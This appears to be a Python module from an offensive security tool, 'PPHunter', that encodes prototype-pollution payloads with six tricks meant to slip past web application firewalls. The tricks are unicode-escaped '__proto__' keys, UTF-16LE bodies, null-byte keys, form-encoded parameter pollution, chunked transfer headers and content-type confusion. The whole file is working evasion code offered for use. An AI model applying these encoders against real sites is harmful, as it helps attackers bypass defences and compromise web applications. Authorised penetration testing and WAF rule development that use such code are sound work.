"""PPHunter — WAF evasion pipeline with 6 encoding strategies."""

from __future__ import annotations

import json
from dataclasses import dataclass
from typing import Any


@dataclass
class EncodedPayload:
    """A WAF-evasion encoded version of a payload."""

    strategy: str
    content_type: str
    body: str | bytes
    extra_headers: dict[str, str]
    description: str


def unicode_escape_encoder(payload: dict[str, Any]) -> EncodedPayload:
    """
    Replace __proto__ with unicode-escaped version in JSON keys.

    Bypasses WAFs that pattern-match on the literal string "__proto__".
    JSON parsers normalize unicode escapes before property access.
    """
    raw = json.dumps(payload)
    encoded = raw.replace('"__proto__"', '"\\u005f\\u005f\\u0070\\u0072\\u006f\\u0074\\u006f\\u005f\\u005f"')
    return EncodedPayload(
        strategy="unicode_escape",
        content_type="application/json",
        body=encoded,
        extra_headers={},
        description="Unicode escape on __proto__ key — bypasses literal string WAF rules",
    )


def utf16le_encoder(payload: dict[str, Any]) -> EncodedPayload:
    """
    Encode the entire JSON payload as UTF-16LE bytes.

    From CVE-2025-55182 PoC. Some WAFs inspect ASCII/UTF-8 only
    and miss UTF-16LE encoded attack strings.
    """
    raw = json.dumps(payload)
    encoded_bytes = raw.encode("utf-16-le")
    return EncodedPayload(
        strategy="utf16le",
        content_type="application/json; charset=utf-16-le",
        body=encoded_bytes,
        extra_headers={},
        description="UTF-16LE encoding — bypasses ASCII-pattern WAF matchers",
    )


def null_byte_encoder(payload: dict[str, Any]) -> EncodedPayload:
    """
    Insert a null byte in the __proto__ key.

    Some JSON parsers strip null bytes before property access.
    WAFs that inspect the raw body do not normalize this.
    """
    raw = json.dumps(payload)
    encoded = raw.replace('"__proto__"', '"__proto__\\u0000"')
    return EncodedPayload(
        strategy="null_byte",
        content_type="application/json",
        body=encoded,
        extra_headers={},
        description="Null byte in key — some parsers normalize, WAFs do not",
    )


def _flatten_to_params(obj: dict[str, Any], prefix: str = "") -> list[tuple[str, str]]:
    """Flatten a nested dict to key=value URL param pairs."""
    params: list[tuple[str, str]] = []
    for k, v in obj.items():
        key = f"{prefix}[{k}]" if prefix else k
        if isinstance(v, dict):
            params.extend(_flatten_to_params(v, key))
        else:
            params.append((key, str(v)))
    return params


def hpp_encoder(payload: dict[str, Any]) -> EncodedPayload:
    """
    Convert JSON payload to URL-encoded form with bracket notation.

    Some WAFs only apply JSON-injection rules to application/json
    content-types. Form-encoded bodies may bypass these rules entirely.
    """
    params = _flatten_to_params(payload)
    body = "&".join(f"{k}={v}" for k, v in params)
    return EncodedPayload(
        strategy="http_param_pollution",
        content_type="application/x-www-form-urlencoded",
        body=body,
        extra_headers={},
        description="Form-encoded PP — WAF JSON rules don't apply to form bodies",
    )


def chunked_encoder(payload: dict[str, Any]) -> EncodedPayload:
    """
    Prepare a chunked transfer encoding for the payload.

    WAF pattern matching on individual TCP chunks often misses strings
    that are only malicious when reassembled. The caller must send
    the body with Transfer-Encoding: chunked.
    """
    raw = json.dumps(payload)
    # Split at the boundary of the dangerous string
    split_point = raw.find("proto") if "proto" in raw else len(raw) // 2
    return EncodedPayload(
        strategy="chunked_transfer",
        content_type="application/json",
        body=raw,  # body stored as-is; caller sends with chunked headers
        extra_headers={
            "Transfer-Encoding": "chunked",
            "X-Chunk-Split": str(split_point),
        },
        description="Chunked transfer — splits payload across TCP segments to evade pattern matching",
    )


def content_type_confusion_encoder(payload: dict[str, Any]) -> EncodedPayload:
    """
    Send JSON payload with a non-JSON content type.

    Some servers accept multiple content types. WAF rules keyed on
    application/json don't inspect text/plain bodies.
    """
    raw = json.dumps(payload)
    return EncodedPayload(
        strategy="content_type_confusion",
        content_type="text/plain",
        body=raw,
        extra_headers={},
        description="Content-type confusion — JSON body with non-JSON content-type header",
    )


class WAFEncoder:
    """
    WAF evasion pipeline with 6 encoding strategies.

    Each strategy transforms a payload dict into an EncodedPayload
    that can be used to bypass WAF pattern matching.
    """

    ENCODERS = {
        "unicode_escape": unicode_escape_encoder,
        "utf16le": utf16le_encoder,
        "null_byte": null_byte_encoder,
        "http_param_pollution": hpp_encoder,
        "chunked_transfer": chunked_encoder,
        "content_type_confusion": content_type_confusion_encoder,
    }

    def encode_all(self, payload: dict[str, Any]) -> list[EncodedPayload]:
        """Encode a payload using all 6 strategies. Returns 6 EncodedPayload objects."""
        return [encoder(payload) for encoder in self.ENCODERS.values()]

    def encode(self, payload: dict[str, Any], strategy: str) -> EncodedPayload:
        """Encode a payload using a specific strategy."""
        if strategy not in self.ENCODERS:
            raise ValueError(f"Unknown strategy: {strategy}. Available: {list(self.ENCODERS.keys())}")
        return self.ENCODERS[strategy](payload)
